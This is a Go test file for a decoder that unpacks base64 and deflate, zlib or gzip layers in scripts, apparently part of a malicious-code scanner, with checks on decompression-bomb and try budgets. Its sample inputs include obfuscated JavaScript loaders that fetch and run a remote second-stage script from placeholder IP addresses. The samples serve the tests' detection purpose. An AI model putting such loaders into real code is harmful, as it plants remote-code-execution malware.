package shell

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"encoding/base64"
	"errors"
	"io"
	"slices"
	"strconv"
	"strings"
	"testing"
)

func compress(kind string, b []byte) []byte {
	var out bytes.Buffer
	var w io.WriteCloser
	switch kind {
	case "zlib":
		w = zlib.NewWriter(&out)
	case "gzip":
		w = gzip.NewWriter(&out)
	default:
		w, _ = flate.NewWriter(&out, flate.BestCompression)
	}
	w.Write(b)
	w.Close()
	return out.Bytes()
}

// Inflate decodes raw deflate, zlib and gzip with a bound; InflateAny finds the kind; a stream cut
// short gives what came before the cut.
func TestInflate(t *testing.T) {
	text := []byte(strings.Repeat("require('https').get('http://203.0.113.45/s2.js');\n", 40))
	for _, kind := range []string{"raw", "zlib", "gzip"} {
		z := compress(kind, text)
		if out, err := Inflate(z, kind, 1<<20); err != nil || !bytes.Equal(out, text) {
			t.Errorf("%s: %d bytes, %v", kind, len(out), err)
		}
		if out, err := InflateAny(z, 1<<20); err != nil || !bytes.Equal(out, text) {
			t.Errorf("%s, any: %d bytes, %v", kind, len(out), err)
		}
		if out, err := Inflate(z, kind, 100); !errors.Is(err, ErrInflateLong) || !bytes.Equal(out, text[:100]) {
			t.Errorf("%s, bound: %d bytes, %v", kind, len(out), err)
		}
		if out, err := Inflate(z[:len(z)/2], kind, 1<<20); !errors.Is(err, io.ErrUnexpectedEOF) || !bytes.HasPrefix(text, out) {
			t.Errorf("%s, cut: %d bytes, %v", kind, len(out), err)
		}
	}
	if _, err := Inflate([]byte("not zlib"), "zlib", 1<<20); !errors.Is(err, zlib.ErrHeader) {
		t.Errorf("header: %v", err)
	}
	if _, err := Inflate(nil, "raw", 1<<20); !errors.Is(err, io.ErrUnexpectedEOF) {
		t.Errorf("empty: %v", err)
	}
	for _, whole := range []bool{false, true} {
		if s, ok := InflatedText(compress("raw", text), whole); !ok || s != string(text) {
			t.Errorf("text, whole %v: %v %q", whole, ok, s)
		}
		if _, ok := InflatedText(compress("raw", bytes.Repeat([]byte{0, 1, 2, 0xff}, 64)), whole); ok {
			t.Errorf("binary is text, whole %v", whole)
		}
		if _, ok := InflatedText([]byte("plain text, no stream"), whole); ok {
			t.Errorf("plain text inflates, whole %v", whole)
		}
	}
	// a stream cut short gives the text before the cut, or nothing when it must be whole
	var varied strings.Builder
	for i := range 2000 {
		varied.WriteString("echo " + strconv.Itoa(i*7919%10007) + " " + strconv.Itoa(i) + ";\n")
	}
	z := compress("raw", []byte(varied.String()))
	if s, ok := InflatedText(z[:len(z)/2], false); !ok || !strings.HasPrefix(varied.String(), s) {
		t.Errorf("cut: %v %q", ok, s)
	}
	if s, ok := InflatedText(z[:len(z)/2], true); ok {
		t.Errorf("cut, whole: %q", s)
	}
	long := []byte(strings.Repeat("x", layerMax+100))
	if s, ok := InflatedText(compress("raw", long), true); !ok || len(s) != layerMax {
		t.Errorf("past layerMax, whole: %v %d", ok, len(s))
	}
}

// A stage deflated before its base64 (raw, zlib or gzip; either alphabet) is a decoded layer. The
// inflates of one call make at most inflateBudget bytes: past runs that inflate to binary, a later
// stream is not read.
func TestDecodeLayersInflate(t *testing.T) {
	stage := "require('https').get('http://198.51.100.61:8080/next.js')"
	for _, kind := range []string{"raw", "zlib", "gzip"} {
		for _, enc := range []*base64.Encoding{base64.RawURLEncoding, base64.StdEncoding} {
			in := `Function(zlib.inflateRawSync(Buffer.from("` + enc.EncodeToString(compress(kind, []byte(stage))) + `","base64url")).toString())()`
			if l := DecodeLayers(in, 3); !slices.Contains(l, stage) {
				t.Errorf("%s: layers %q", kind, l)
			}
		}
	}
	bomb := base64.StdEncoding.EncodeToString(compress("raw", make([]byte, layerMax)))
	tail := " " + base64.StdEncoding.EncodeToString(compress("raw", []byte(stage)))
	if l := DecodeLayers(strings.Repeat(bomb+" ", 3)+tail, 1); !slices.Contains(l, stage) {
		t.Errorf("within the budget: %q", l)
	}
	if l := DecodeLayers(strings.Repeat(bomb+" ", inflateBudget/layerMax)+tail, 1); len(l) != 0 {
		t.Errorf("past the budget: %q", l)
	}
}

// Each inflate try costs inflateTry at least, so a budget makes a bounded number of tries however
// many runs fail; a run that cannot start a stream (16 A's: a stored block whose LEN and NLEN do
// not agree) is no try at all. Callers of one request share a budget.
func TestDecodeLayersTries(t *testing.T) {
	zeros := strings.Repeat(strings.Repeat("A", 16)+".", 3800) // 64 KiB of runs of 12 zero bytes
	bomb := base64.StdEncoding.EncodeToString(compress("raw", bytes.Repeat([]byte("AAAAAAAAAAAAAAAA."), 64<<10/17)))
	tries := func(f func()) int64 {
		n := inflateTries.Load()
		f()
		return inflateTries.Load() - n
	}
	if n := tries(func() { DecodeLayers(zeros, 3) }); n != 0 {
		t.Errorf("runs of zeros: %d tries", n)
	}
	if n := tries(func() { DecodeLayers(strings.Repeat(bomb+" ", 4)+zeros, 3) }); n > 4+int64(inflateBudget/inflateTry) {
		t.Errorf("four inflating streams and runs of zeros: %d tries", n)
	}
	bad := base64.RawStdEncoding.EncodeToString(append([]byte{4}, bytes.Repeat([]byte{0xff}, 11)...)) // a dynamic block with 288 literal codes
	if n := tries(func() { DecodeLayers(strings.Repeat(bad+".", 1000), 3) }); n != inflateBudget/inflateTry {
		t.Errorf("1000 runs that fail to inflate: %d tries, want %d", n, inflateBudget/inflateTry)
	}
	b := NewLayerBudget()
	n := tries(func() {
		for range 3 {
			DecodeLayersIn(strings.Repeat(bad+".", 1000), 2, b, false)
		}
	})
	if n != inflateBudget/inflateTry || *b > 0 {
		t.Errorf("one budget for three texts: %d tries, %d left", n, *b)
	}
}
